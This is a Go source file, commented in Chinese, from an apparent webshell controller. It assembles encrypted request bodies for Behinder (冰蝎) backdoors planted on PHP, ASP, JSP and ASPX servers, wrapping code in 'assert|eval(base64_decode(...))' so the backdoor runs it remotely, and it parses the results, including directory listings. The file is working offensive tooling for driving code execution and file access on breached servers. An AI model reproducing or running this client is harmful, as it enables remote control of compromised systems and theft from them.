// Package payload 组装发往冰蝎马的请求体，并解析马回来的响应。
//
// 冰蝎与哥斯拉在「载荷怎么到服务端」上完全不同：
//
//	哥斯拉   每种语言一个固定「入口马」，之后靠 methodName + 参数 驱动；
//	冰蝎     每次请求都现场投一段**可执行代码**（PHP/ASP 是源码，JSP/ASPX
//	         是编译好的类/程序集），马解密后直接 eval / defineClass / Load。
//
// 所以本包的做法是：
//
//	php / asp  自写源码载荷，参数以 base64 内嵌（源码里只有 ASCII）
//	jsp        预编译 U.class，参数走「请求体第二行 + 请求头」
//	aspx       复用冰蝎官方 Cmd/BasicInfo/FileOperation/Echo.dll，参数以
//	           ~~~~~~name:base64,... 追加在程序集后面（官方载荷自己的约定）
//
// 统一的参数格式（Go 侧与 php/asp/jsp 载荷严格对称）：
//
//	每行  key:base64(rawValue)，text 字段就是 UTF-8 字节，文件块就是原始字节
//
// 统一的响应格式：
//
//	status:base64("success")
//	msg:base64(原始结果字节)
package payload

import (
	"encoding/base64"
	"fmt"
	"strings"

	"xuantong/webshelllistener/engines/behinder/codec"
)

// Params 是一次动作的参数集合（值为原始字节：文本按 UTF-8、文件块按原样）。
type Params map[string][]byte

// SetStr 写入一个文本参数。
func (p Params) SetStr(k, v string) { p[k] = []byte(v) }

// SetInt 写入一个整数参数。
func (p Params) SetInt(k string, v int64) { p[k] = []byte(fmt.Sprintf("%d", v)) }

// Marshal 序列化成 `key:base64\n…` 文本。
func (p Params) Marshal() string {
	var b strings.Builder
	for k, v := range p {
		b.WriteString(k)
		b.WriteByte(':')
		b.WriteString(base64.StdEncoding.EncodeToString(v))
		b.WriteByte('\n')
	}
	return b.String()
}

// Request 是一次请求的产物：请求体 + 需要额外带的请求头。
type Request struct {
	Body    []byte
	Headers map[string]string
}

// Build 按脚本类型组装请求。
//
// key 是冰蝎密钥（md5(口令)[:16]），载荷自己也会带一份：PHP/ASP 从马的
// $_SESSION['k']/Session("k") 取，JSP 从 X-Bh-K 请求头取。
func Build(c *codec.Codec, p Params) (*Request, error) {
	blob := base64.StdEncoding.EncodeToString([]byte(p.Marshal()))
	switch c.Lang() {
	case codec.LangPHP:
		body, err := c.Encode(phpWrap(phpSource(c, blob)))
		if err != nil {
			return nil, err
		}
		return &Request{Body: body}, nil

	case codec.LangASP:
		src := strings.ReplaceAll(aspShell, "__PARAMS__", blob)
		src = strings.ReplaceAll(src, "__KEY__", c.Key())
		body, err := c.Encode([]byte(src))
		if err != nil {
			return nil, err
		}
		return &Request{Body: body}, nil

	case codec.LangJSP:
		return buildJSP(c, blob)
	}
	return nil, fmt.Errorf("不支持的脚本类型: %s（aspx 由 BuildASPX 单独组装）", c.Lang())
}

// Plain 返回加密前的载荷明文（php/asp 是源码，jsp 是「类字节 + 参数行」）。
// 排障用：可以直接拿去 `php -l` 语法检查或人工核对。
func Plain(c *codec.Codec, p Params) ([]byte, error) {
	blob := base64.StdEncoding.EncodeToString([]byte(p.Marshal()))
	switch c.Lang() {
	case codec.LangPHP:
		return phpWrap(phpSource(c, blob)), nil
	case codec.LangASP:
		src := strings.ReplaceAll(aspShell, "__PARAMS__", blob)
		src = strings.ReplaceAll(src, "__KEY__", c.Key())
		return []byte(src), nil
	case codec.LangJSP:
		out := append([]byte{}, jspClass...)
		out = append(out, '\n')
		out = append(out, blob...)
		return out, nil
	}
	return nil, fmt.Errorf("aspx 载荷由官方程序集组装，无常规明文")
}

// Parse 解析 `status:/msg:` 文本块。
func Parse(text []byte) (status string, msg []byte, err error) {
	var stat, body string
	for _, line := range strings.Split(string(text), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		k, v, ok := strings.Cut(line, ":")
		if !ok {
			continue
		}
		raw, derr := base64.StdEncoding.DecodeString(v)
		if derr != nil {
			continue
		}
		switch k {
		case "status":
			stat = string(raw)
		case "msg":
			body = string(raw)
		}
	}
	if stat == "" {
		return "", nil, fmt.Errorf("响应缺少 status 段（明文前 200 字节: %s）", snippet(text))
	}
	return stat, []byte(body), nil
}

// ParseKV 把 `key:base64` 文本块解析成 map[string]string（info 动作用）。
func ParseKV(text []byte) map[string]string {
	out := map[string]string{}
	for _, line := range strings.Split(string(text), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		k, v, ok := strings.Cut(line, ":")
		if !ok {
			continue
		}
		raw, err := base64.StdEncoding.DecodeString(v)
		if err != nil {
			continue
		}
		out[k] = string(raw)
	}
	return out
}

// ParseList 解析 ls 的结果行：b64(name)|size|isDir|b64(time)|b64(perm)。
func ParseList(text []byte) []Entry {
	var out []Entry
	for _, line := range strings.Split(string(text), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		f := strings.Split(line, "|")
		if len(f) < 5 {
			continue
		}
		name, err := base64.StdEncoding.DecodeString(f[0])
		if err != nil {
			continue
		}
		var size int64
		fmt.Sscanf(f[1], "%d", &size)
		tm, _ := base64.StdEncoding.DecodeString(f[3])
		pm, _ := base64.StdEncoding.DecodeString(f[4])
		out = append(out, Entry{
			Name:  string(name),
			Size:  size,
			IsDir: strings.TrimSpace(f[2]) == "1",
			Time:  string(tm),
			Perm:  string(pm),
		})
	}
	return out
}

// Entry 是一条目录项（与 engines.Entry 对齐，避免循环依赖）。
type Entry struct {
	Name  string
	Size  int64
	IsDir bool
	Time  string
	Perm  string
}

func snippet(b []byte) string {
	s := strings.ReplaceAll(string(b), "\n", " ")
	if len(s) > 200 {
		s = s[:200] + "..."
	}
	return s
}

// phpSource 把参数与密钥填进 PHP 载荷模板。
func phpSource(c *codec.Codec, blob string) []byte {
	src := strings.ReplaceAll(phpShell, "__PARAMS__", blob)
	src = strings.ReplaceAll(src, "__KEY__", c.Key())
	return []byte(src)
}

// phpWrap 把源码套进冰蝎 PHP 马的入口约定：马会把明文按 `|` 切成两段，
// 只用第二段 eval，所以这里发 `assert|eval(base64_decode('…'));`——
// 与冰蝎官方客户端一致，也顺带解决了源码里出现 `|`（目录项分隔符）的问题。
func phpWrap(src []byte) []byte {
	var b strings.Builder
	b.WriteString("assert|eval(base64_decode('")
	b.WriteString(base64.StdEncoding.EncodeToString(src))
	b.WriteString("'));")
	return []byte(b.String())
}
